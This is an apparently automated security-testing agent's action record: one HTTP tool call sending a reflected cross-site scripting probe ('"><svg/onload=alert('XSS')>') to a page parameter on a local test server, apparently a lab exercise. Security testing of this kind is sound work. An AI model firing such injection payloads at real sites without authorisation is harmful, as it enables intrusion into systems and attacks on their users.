# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"提交反射探测 payload 到 name 参数，观察是否原样回显及上下文","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"name=","packet":"GET /page?name=%22%3E%3Csvg%2Fonload%3Dalert(%27XSS%27)%3E HTTP/1.1\r\nHost: 127.0.0.1:33078\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n","timeout":10},"identifier":"probe_page_xss_payload"}
```

